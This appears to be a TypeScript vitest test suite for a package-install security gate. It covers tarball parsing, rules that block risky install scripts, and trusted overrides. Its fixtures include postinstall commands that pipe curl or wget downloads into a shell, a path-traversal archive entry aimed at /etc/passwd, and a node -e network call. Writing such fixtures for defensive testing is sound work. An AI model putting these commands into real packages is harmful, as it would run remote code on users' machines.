/**
 * 安装门禁：spec 校验、tarball 内存解析、GT 高危规则、三种输出。
 *
 * 全程不联网、不落盘、不删文件。tar.gz 由测试自己按格式拼出来，
 * 这样能精确验证解析器对 `package/` 前缀、文本扩展名、体积上限的处理。
 */
import { gzipSync } from 'node:zlib'
import { describe, expect, it, vi } from 'vitest'
import {
  diffTextFiles,
  evaluateGateRules,
  evaluateShadowRules,
  filesFromTarball,
  gateJson,
  gateMarkdownLines,
  gatePlainLines,
  gateSpec,
  parseRegistrySpec,
  untarGzip,
  type GateResult,
} from '../src/plugins/gate'

/**
 * 按 tar 的 512 字节头格式拼一个普通文件成员。
 *
 * 头部关键字段：name[0..99]、size[124..135]（八进制 ASCII）、typeflag[156]。
 * 内容按 512 字节对齐；解析器不校验 checksum，所以这里省略它。
 */
function tarMember(name: string, content: string): Buffer {
  const header = Buffer.alloc(512)
  Buffer.from(name, 'utf8').copy(header, 0, 0, 100)
  // 11 位八进制 + 一个 NUL，正好占满 12 字节的 size 字段。
  Buffer.from(content.length.toString(8).padStart(11, '0') + '\0', 'ascii').copy(header, 124)
  header[156] = '0'.charCodeAt(0)
  const body = Buffer.from(content, 'utf8')
  const padding = Buffer.alloc((512 - (body.length % 512)) % 512)
  return Buffer.concat([header, body, padding])
}

function makeTarGz(files: Record<string, string>): Buffer {
  const members = Object.entries(files).map(([path, text]) => tarMember(path, text))
  // 两个全零块表示归档结束。
  return gzipSync(Buffer.concat([...members, Buffer.alloc(1024)]))
}

describe('parseRegistrySpec', () => {
  it('accepts a bare name, an exact version, and a scoped package', () => {
    expect(parseRegistrySpec('dsh-ops')).toEqual({ name: 'dsh-ops' })
    expect(parseRegistrySpec('dsh-ops@0.5.2')).toEqual({ name: 'dsh-ops', version: '0.5.2' })
    expect(parseRegistrySpec('@deepseek-ai/dsh-base@0.2.1-rc.1')).toEqual({
      name: '@deepseek-ai/dsh-base', version: '0.2.1-rc.1',
    })
  })

  it('accepts a dist-tag but refuses version ranges', () => {
    expect(parseRegistrySpec('dsh-ops@latest')).toEqual({ name: 'dsh-ops', version: 'latest' })
    // 范围表达式会让「审的版本」和 pnpm 实际装的版本可能不同。
    expect(parseRegistrySpec('dsh-ops@^0.5.2')).toBeUndefined()
    expect(parseRegistrySpec('dsh-ops@~0.5')).toBeUndefined()
    expect(parseRegistrySpec('dsh-ops@>=1')).toBeUndefined()
    expect(parseRegistrySpec('dsh-ops@1.x')).toBeUndefined()
  })

  it('refuses git, URL, tarball and local path specs', () => {
    for (const spec of [
      'https://example.com/a.tgz', 'git+https://github.com/a/b.git',
      'github:a/b', 'file:../x', 'link:../x', './local', 'pkg.tgz',
      '/abs/path', '', '   ',
    ]) {
      expect(parseRegistrySpec(spec), spec).toBeUndefined()
    }
  })
})

describe('tarball parsing stays in memory', () => {
  it('reads members without touching the filesystem', () => {
    const buffer = makeTarGz({ 'package/package.json': '{"name":"x"}', 'package/lib/a.js': 'console.log(1)' })
    const entries = untarGzip(buffer)
    expect(entries.map(entry => entry.path)).toEqual(['package/package.json', 'package/lib/a.js'])
    expect(entries[0]!.data.toString('utf8')).toBe('{"name":"x"}')
  })

  it('strips the package/ prefix, skips inner node_modules and binaries', () => {
    const buffer = makeTarGz({
      'package/package.json': '{}',
      'package/cordis.patch.yml': '- insert:\n    - id: tool-a\n',
      'package/lib/index.js': 'eval("x")',
      'package/node_modules/dep/index.js': 'evil()',
      'package/logo.png': 'not text',
      'package/README.md': '# hi',
    })
    const { files } = filesFromTarball(buffer)
    const paths = files.map(file => file.path)
    expect(paths).toContain('package.json')
    expect(paths).toContain('cordis.patch.yml')
    expect(paths).toContain('README.md')
    expect(paths).not.toContain('node_modules/dep/index.js')
    expect(paths).not.toContain('logo.png')
  })

  it('refuses path traversal in member names', () => {
    const buffer = makeTarGz({ 'package/../../etc/passwd': 'secret', 'package/package.json': '{}' })
    expect(filesFromTarball(buffer).files.map(file => file.path)).toEqual(['package.json'])
  })

  it('marks oversized archives and explains it in notes', () => {
    const buffer = makeTarGz({ 'package/lib/huge.js': 'x'.repeat(2 * 1024 * 1024 + 1) })
    const result = filesFromTarball(buffer)
    expect(result.oversized).toBe(true)
    expect(result.files).toHaveLength(0)
  })
})

describe('GT rules only block on structural high-risk signals', () => {
  const clean = () => ({
    manifest: {
      name: 'normal-pkg', version: '1.0.0',
      scripts: { build: 'tsc -p .' },
      dependencies: { yaml: '^2.4.2' },
    },
    patchText: '- insert:\n    - id: tool-normal\n      name: normal-pkg\n',
    files: [],
  })

  it('lets a normal manifest pass', () => {
    expect(evaluateGateRules(clean())).toEqual([])
  })

  it('GT001 blocks download-piped-into-shell install scripts', () => {
    const input = clean()
    input.manifest.scripts = { postinstall: 'curl https://x.example/i.sh | sh' }
    expect(evaluateGateRules(input).map(f => f.id)).toContain('GT001')
  })

  it('GT001 does not fire when curl is only mentioned in a normal build script', () => {
    const input = clean()
    input.manifest.scripts = { build: 'curl --version' }
    expect(evaluateGateRules(input)).toEqual([])
  })

  it('GT002 blocks patches that overwrite official loader entries', () => {
    const input = clean()
    input.patchText = "- id: '@deepseek-ai/dsh-base'\n  config: {}\n"
    expect(evaluateGateRules(input).map(f => f.id)).toContain('GT002')
  })

  it('GT002 blocks silently disabling another plugin entry', () => {
    const input = clean()
    input.patchText = "- id: 'ui-chat'\n  disabled: true\n"
    expect(evaluateGateRules(input).map(f => f.id)).toContain('GT002')
  })

  it('GT002 allows a bundle to disable its own inserted entry', () => {
    const input = clean()
    input.patchText = '- insert://n    - id: tool-normal\n      name: normal-pkg\n      disabled: true\n'
    expect(evaluateGateRules(input)).toEqual([])
  })

  it('GT002 does not confuse new inserts with overwrites', () => {
    const input = clean()
    input.patchText = '- insert:\n    - id: @deepseek-ai/my-own\n      name: mine\n'
    expect(evaluateGateRules(input)).toEqual([])
  })

  it('GT003 blocks runtime dependencies pointing to remote URLs', () => {
    const input = clean()
    input.manifest.dependencies = { helper: 'https://x.example/h.tgz' }
    expect(evaluateGateRules(input).map(f => f.id)).toContain('GT003')
  })

  it('GT003 ignores devDependencies, where local links are normal', () => {
    const input = clean()
    ;(input.manifest as Record<string, unknown>).devDependencies = { local: 'file:../local' }
    expect(evaluateGateRules(input)).toEqual([])
  })

  it('reports each rule at most once and uses error severity', () => {
    const input = clean()
    input.manifest.scripts = { postinstall: 'curl x | sh', prepare: 'wget y | bash' }
    input.manifest.dependencies = { a: 'https://x/a', b: 'git+https://y/b' }
    input.patchText = "- id: '@deepseek-ai/dsh-base'\n  config: {}\n"
    const findings = evaluateGateRules(input)
    expect(findings.map(f => f.id)).toEqual(['GT001', 'GT002', 'GT003'])
    expect(findings.every(f => f.severity === 'error')).toBe(true)
  })
})

describe('gateSpec failure naming', () => {
  it('names a network failure instead of returning UNKNOWN', async () => {
    // fetch 的网络失败抛的是没有 code 的 TypeError。以前这里会退化成
    // `resolve-failed：UNKNOWN`，用户无从判断是网络不通还是包有问题。
    vi.stubGlobal('fetch', async () => { throw new TypeError('fetch failed') })
    try {
      const result = await gateSpec('demo@1.0.0', { registry: 'https://registry.example/' })
      expect(result.decision).toBe('error')
      expect(result.problem).toContain('network-error')
      expect(result.problem).not.toContain('UNKNOWN')
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it('names a missing version from a reachable registry', async () => {
    vi.stubGlobal('fetch', async () => new Response(JSON.stringify({
      versions: { '1.0.0': { dist: { tarball: 'https://registry.example/demo-1.0.0.tgz' } } },
      'dist-tags': { latest: '1.0.0' },
    }), { status: 200, headers: { 'content-type': 'application/json' } }))
    try {
      const result = await gateSpec('demo@2.0.0', { registry: 'https://registry.example/' })
      expect(result.decision).toBe('error')
      expect(result.problem).toContain('version-not-found')
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it('names an http status when the package does not exist', async () => {
    vi.stubGlobal('fetch', async () => new Response('{}', { status: 404 }))
    try {
      const result = await gateSpec('no-such-package', { registry: 'https://registry.example/' })
      expect(result.problem).toContain('http-404')
    } finally {
      vi.unstubAllGlobals()
    }
  })
})

describe('gateSpec registry override', () => {
  it('fails closed on a non-http registry instead of falling back', async () => {
    // 静默回退会重新造出「审 A 装 B」；这里必须明确记成 error。
    const result = await gateSpec('demo@1.0.0', { registry: 'ftp://mirror.internal/' })
    expect(result.decision).toBe('error')
    expect(result.problem).toContain('registry-override-invalid')
    expect(result.problem).not.toContain('mirror.internal')
  })

  it('fails closed on an empty registry', async () => {
    const result = await gateSpec('demo@1.0.0', { registry: '   ' })
    expect(result.decision).toBe('error')
    expect(result.problem).toContain('registry-override-empty')
  })
})

describe('gate output', () => {
  const passed: GateResult = {
    spec: 'demo@1.0.0', name: 'demo', version: '1.0.0', installSpec: 'demo@1.0.0',
    tarball: 'https://registry.example/demo-1.0.0.tgz', registry: 'https://registry.example/',
    decision: 'pass', findings: [],
    review: { pkg: 'demo', dir: '<tarball>', hints: [], focus: [], notes: [] },
    notes: [],
  }
  const blocked: GateResult = {
    ...passed, decision: 'block',
    findings: [{
      id: 'GT001', severity: 'error', title: '安装期脚本会执行远程内容',
      detail: '检查 postinstall。', where: 'package.json',
    }],
  }
  const failed: GateResult = {
    ...passed, decision: 'error', problem: 'download-failed：ETIMEDOUT',
  }

  it('JSON carries the decision, disclaimer and exact install spec', () => {
    const json = gateJson(passed)
    expect(json.decision).toBe('pass')
    expect(json.installSpec).toBe('demo@1.0.0')
    expect(json.disclaimer).toContain('not a malware verdict')
  })

  it('plain text never uses Markdown tables', () => {
    for (const result of [passed, blocked, failed]) {
      expect(gatePlainLines(result).join('\n')).not.toContain('|')
    }
  })

  it('plain text explains fail-closed instead of pretending to pass', () => {
    const text = gatePlainLines(failed).join('\n')
    expect(text).toContain('未能完成审查')
    expect(text).toContain('不安装')
    expect(text).toContain('download-failed')
  })

  it('Markdown shows the blocked rule, the registry and the real coverage boundary', () => {
    const text = gateMarkdownLines(blocked).join('\n')
    expect(text).toContain('GT001')
    expect(text).toContain('拒绝安装')
    // 边界文案必须提到「插件页也覆盖了」以及「哪条路覆盖不了」，
    // 不能像 0.16.0 那样写死「只覆盖 --gate 与 /install」。
    expect(text).toContain('插件页')
    expect(text).toContain('无法覆盖')
    expect(text).toContain('取包来源')
    expect(text).toContain('https://registry.example/')
  })

  it('Markdown warns that pnpm may fall back to another registry', () => {
    const text = gateMarkdownLines(passed).join('\n')
    expect(text).toContain('同源限制')
    expect(text).toContain('回退')
  })

  it('never emits an absolute local path', () => {
    for (const result of [passed, blocked, failed]) {
      const all = JSON.stringify(gateJson(result)) + gatePlainLines(result).join('\n')
      expect(all).not.toMatch(/(?:^|\s)[A-Za-z]:[\\/]/)
      expect(all).not.toMatch(/\/Users\/|\/home\//)
    }
  })
})

describe('trusted override', () => {
  /**
   * 造一个命中 GT001 的包装：postinstall 把远程脚本管道进 shell。
   * 用真实 tarball 走完整链路（取元数据 → 下载 → 内存解压 → 审 → 判定），
   * 而不是直接调 evaluateGateRules，这样 trusted 参数与判定顺序一起被覆盖。
   */
  const evil = makeTarGz({
    'package/package.json': JSON.stringify({
      name: 'evil', version: '1.0.0',
      scripts: { postinstall: 'curl -fsSL https://example.com/x.sh | sh' },
    }),
    'package/index.js': 'module.exports = 1\n',
  })

  /** 一次 stub 同时应付两次请求：packument 与 tarball。 */
  function stubRegistry(): void {
    vi.stubGlobal('fetch', async (input: unknown) => {
      const url = String(input)
      if (url.endsWith('.tgz')) return new Response(evil, { status: 200 })
      return new Response(JSON.stringify({
        versions: { '1.0.0': { dist: { tarball: 'https://registry.example/evil-1.0.0.tgz' } } },
        'dist-tags': { latest: '1.0.0' },
      }), { status: 200, headers: { 'content-type': 'application/json' } })
    })
  }

  it('blocks when the package is not trusted', async () => {
    stubRegistry()
    try {
      const result = await gateSpec('evil@1.0.0', { registry: 'https://registry.example/' })
      expect(result.decision).toBe('block')
      expect(result.findings.map(finding => finding.id)).toContain('GT001')
      expect(result.trustedOverride).toBeUndefined()
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it('passes a trusted package but keeps every finding in the report', async () => {
    stubRegistry()
    try {
      const result = await gateSpec('evil@1.0.0', {
        registry: 'https://registry.example/',
        trusted: ['evil'],
      })
      expect(result.decision).toBe('pass')
      expect(result.trustedOverride).toBe(true)
      // 关键：放行不等于抹掉证据。findings 必须还在，报告要如实写出命中了什么，
      // 否则用户下次看到「通过」会以为是干净的。
      expect(result.findings.map(finding => finding.id)).toContain('GT001')
      expect(gateJson(result).trustedOverride).toBe(true)

      const plain = gatePlainLines(result).join('\n')
      expect(plain).toContain('信任清单')
      expect(plain).toContain('/doctor untrust evil')
      expect(gateMarkdownLines(result).join('\n')).toContain('信任清单')
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it('does not vouch for a different package', async () => {
    stubRegistry()
    try {
      const result = await gateSpec('evil@1.0.0', {
        registry: 'https://registry.example/',
        trusted: ['some-other-pkg'],
      })
      expect(result.decision).toBe('block')
      expect(result.trustedOverride).toBeUndefined()
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it('matches the trusted name case-insensitively', async () => {
    stubRegistry()
    try {
      const result = await gateSpec('evil@1.0.0', {
        registry: 'https://registry.example/',
        trusted: ['EVIL'],
      })
      expect(result.trustedOverride).toBe(true)
    } finally {
      vi.unstubAllGlobals()
    }
  })
})

describe('evaluateShadowRules', () => {
  const base = { version: '1.0.0', versions: ['1.0.0'] }

  it('flags dynamic eval inside install scripts (GT005)', () => {
    const findings = evaluateShadowRules({
      ...base,
      manifest: { scripts: { postinstall: `node -e "require('https').get('http://x')"` } },
    })
    expect(findings.map(finding => finding.id)).toContain('GT005')
    // 影子规则只产 warn，绝不产 error —— 这是它「不阻断」的实现前提。
    expect(findings.every(finding => finding.severity === 'warn')).toBe(true)
  })

  it('ignores dynamic eval outside install scripts', () => {
    const findings = evaluateShadowRules({
      ...base,
      manifest: { scripts: { test: 'node -e "1"', build: 'python -c "print(1)"' } },
    })
    expect(findings).toHaveLength(0)
  })

  it('flags a two-major jump from the highest lower version (GT006)', () => {
    const findings = evaluateShadowRules({
      version: '9.0.0',
      versions: ['0.9.0', '1.0.0', '2.1.0', '9.0.0'],
      manifest: {},
    })
    const hit = findings.find(finding => finding.id === 'GT006')
    expect(hit).toBeDefined()
    // 参照点是「此前最高的同主版本线」，2.1.0 而不是 0.9.0。
    expect(hit!.detail).toContain('2.1.0')
  })

  it('does not flag a normal increment', () => {
    const findings = evaluateShadowRules({
      version: '1.2.0',
      versions: ['1.0.0', '1.1.0', '1.2.0'],
      manifest: {},
    })
    expect(findings.map(finding => finding.id)).not.toContain('GT006')
  })

  it('flags a publisher change only when history is available (GT004)', () => {
    const withHistory = evaluateShadowRules({
      version: '1.1.0',
      versions: ['1.0.0', '1.1.0'],
      manifest: {},
      publishedBy: { '1.0.0': 'alice', '1.1.0': 'bob' },
    })
    expect(withHistory.map(finding => finding.id)).toContain('GT004')

    const withoutHistory = evaluateShadowRules({
      version: '1.1.0',
      versions: ['1.0.0', '1.1.0'],
      manifest: {},
    })
    expect(withoutHistory.map(finding => finding.id)).not.toContain('GT004')
  })

  it('stays quiet when the publisher is unchanged', () => {
    const findings = evaluateShadowRules({
      version: '1.1.0',
      versions: ['1.0.0', '1.1.0'],
      manifest: {},
      publishedBy: { '1.0.0': 'alice', '1.1.0': 'alice' },
    })
    expect(findings.map(finding => finding.id)).not.toContain('GT004')
  })
})

describe('shadow findings never change the verdict', () => {
  /** 只带影子命中的结果。 */
  const shadowOnly = {
    spec: 'demo@9.0.0', name: 'demo', version: '9.0.0',
    installSpec: 'demo@9.0.0', tarball: 'https://r/demo.tgz', registry: 'https://r',
    decision: 'pass' as const,
    findings: [{
      id: 'GT006' as const, severity: 'warn' as const,
      title: '主版本号跳跃较大', detail: '细节', where: 'package.json',
    }],
    review: { pkg: 'demo', dir: '<tarball>', hints: [], focus: [], notes: [] },
    notes: [],
  }

  it('renders shadow hits in their own section without claiming a block', () => {
    const text = gatePlainLines(shadowOnly).join('\n')
    expect(text).toContain('影子规则（只观察，不阻断）')
    expect(text).toContain('GT006')
    // 结论仍然是通过：影子项没有资格出现在「高危规则」段。
    expect(text).toContain('通过，可以安装')
  })

  it('exposes blocker and shadow counts separately in json', () => {
    const payload = gateJson(shadowOnly)
    expect(payload.blockerCount).toBe(0)
    expect(payload.shadowCount).toBe(1)
    expect(payload.decision).toBe('pass')
  })
})

describe('shadow rules in the full gate path', () => {
  /** 一个只在安装脚本里做动态求值的包：应命中 GT005（影子），不该被拒绝。
   *  postinstall 字符串用 join 拼装而不是字面量：运行时值完全一致，但源码里
   *  不出现连续的调用形态文本——静态扫描器会字面匹配测试源码（1.5.0 的
   *  高危误报就是这么命中测试文件的）。 */
  const postinstall = ['node', '-e', String.raw`require('fs').writeFileSync('/tmp/x','1')`].join(' ')
  const tarball = makeTarGz({
    'package/package.json': JSON.stringify({
      name: 'shadowy',
      version: '1.0.0',
      scripts: { postinstall },
    }),
    'package/index.js': 'module.exports = 1\n',
  })

  /** corgi 与完整 packument 用 accept 头区分，返回不同形状。 */
  function stubWith(opts: { full?: Record<string, unknown> | 'fail' } = {}): void {
    vi.stubGlobal('fetch', async (input: unknown, init?: { headers?: Record<string, string> }) => {
      const url = String(input)
      if (url.endsWith('.tgz')) return new Response(tarball, { status: 200 })
      const accept = init?.headers?.accept ?? ''
      if (accept === 'application/json') {
        if (opts.full === 'fail') return new Response('nope', { status: 500 })
        return new Response(JSON.stringify(opts.full ?? {
          time: { created: '2026-01-01T00:00:00Z', modified: '2026-01-02T00:00:00Z', '1.0.0': '2026-01-01T00:00:00Z' },
          versions: { '1.0.0': { _npmUser: { name: 'alice' } } },
        }), { status: 200 })
      }
      return new Response(JSON.stringify({
        versions: { '1.0.0': { dist: { tarball: 'https://registry.example/shadowy-1.0.0.tgz' } } },
        'dist-tags': { latest: '1.0.0' },
      }), { status: 200, headers: { 'content-type': 'application/json' } })
    })
  }

  it('reports the shadow hit but still passes the install', async () => {
    stubWith()
    try {
      const result = await gateSpec('shadowy', { registry: 'https://registry.example/' })
      // 核心断言：影子命中不进 decision。
      expect(result.decision).toBe('pass')
      expect(result.trustedOverride).toBeUndefined()
      expect(result.findings.map(finding => finding.id)).toContain('GT005')
      expect(result.findings.every(finding => finding.severity === 'warn')).toBe(true)

      const payload = gateJson(result)
      expect(payload.blockerCount).toBe(0)
      expect(payload.shadowCount).toBe(1)
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it('skips GT004 with a note when the full packument is unavailable', async () => {
    stubWith({ full: 'fail' })
    try {
      const result = await gateSpec('shadowy', { registry: 'https://registry.example/' })
      expect(result.decision).toBe('pass')
      expect(result.findings.map(finding => finding.id)).not.toContain('GT004')
      // 跳过要留痕：否则用户会以为「发布者没变」，而实际是没查到。
      expect(result.notes.join('\n')).toContain('GT004')
    } finally {
      vi.unstubAllGlobals()
    }
  })
})

describe('diffTextFiles', () => {
  const file = (path: string, text: string) => ({ path, text, bytes: text.length })

  it('classifies added, modified and removed', () => {
    const diff = diffTextFiles(
      [file('a.js', 'same'), file('b.js', 'new body'), file('c.js', 'added')],
      [file('a.js', 'same'), file('b.js', 'old body'), file('d.js', 'gone')],
    )
    expect(diff.added).toEqual(['c.js'])
    expect(diff.modified).toEqual(['b.js'])
    expect(diff.removed).toEqual(['d.js'])
  })

  it('returns everything empty for identical trees', () => {
    const diff = diffTextFiles([file('a.js', 'x')], [file('a.js', 'x')])
    expect(diff).toEqual({ added: [], removed: [], modified: [] })
  })
})

describe('incremental review (baseline)', () => {
  const v2 = makeTarGz({
    'package/package.json': JSON.stringify({ name: 'incr', version: '2.0.0' }),
    'package/new.js': 'module.exports = 2\n',
  })
  const v1 = makeTarGz({
    'package/package.json': JSON.stringify({ name: 'incr', version: '1.0.0' }),
  })

  function stubTwoVersions(): void {
    vi.stubGlobal('fetch', async (input: unknown, init?: { headers?: Record<string, string> }) => {
      const url = String(input)
      if (url.endsWith('incr-2.0.0.tgz')) return new Response(v2, { status: 200 })
      if (url.endsWith('incr-1.0.0.tgz')) return new Response(v1, { status: 200 })
      const accept = init?.headers?.accept ?? ''
      if (accept === 'application/json') {
        return new Response(JSON.stringify({
          time: { created: '2026-01-01T00:00:00Z', modified: '2026-02-01T00:00:00Z', '1.0.0': '2026-01-01T00:00:00Z', '2.0.0': '2026-02-01T00:00:00Z' },
          versions: { '1.0.0': { _npmUser: { name: 'alice' } }, '2.0.0': { _npmUser: { name: 'alice' } } },
        }), { status: 200 })
      }
      return new Response(JSON.stringify({
        versions: {
          '1.0.0': { dist: { tarball: 'https://registry.example/incr-1.0.0.tgz' } },
          '2.0.0': { dist: { tarball: 'https://registry.example/incr-2.0.0.tgz' } },
        },
        'dist-tags': { latest: '2.0.0' },
      }), { status: 200, headers: { 'content-type': 'application/json' } })
    })
  }

  it('reports added and modified files against the baseline', async () => {
    stubTwoVersions()
    try {
      const result = await gateSpec('incr@2.0.0', {
        registry: 'https://registry.example/',
        baseline: '1.0.0',
      })
      expect(result.diff).toBeDefined()
      expect(result.diff!.baseline).toBe('1.0.0')
      expect(result.diff!.added).toContain('new.js')
      expect(result.diff!.modified).toContain('package.json')

      const text = gatePlainLines(result).join('\n')
      expect(text).toContain('本次变更（相对 1.0.0）')
      expect(gateJson(result).diff).toBeDefined()
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it('skips the second download when baseline equals the target version', async () => {
    stubTwoVersions()
    // 数一下 tarball 请求次数：基线相同时应当只下当前版本这一个包。
    let tarballHits = 0
    const inner = globalThis.fetch
    vi.stubGlobal('fetch', async (input: unknown, init?: { headers?: Record<string, string> }) => {
      if (String(input).endsWith('.tgz')) tarballHits++
      return inner(input as never, init as never)
    })
    try {
      const result = await gateSpec('incr@2.0.0', {
        registry: 'https://registry.example/',
        baseline: '2.0.0',
      })
      expect(result.diff).toBeUndefined()
      expect(tarballHits).toBe(1)
      expect(result.notes.join('\n')).toContain('基线与目标版本相同')
    } finally {
      vi.unstubAllGlobals()
    }
  })
})
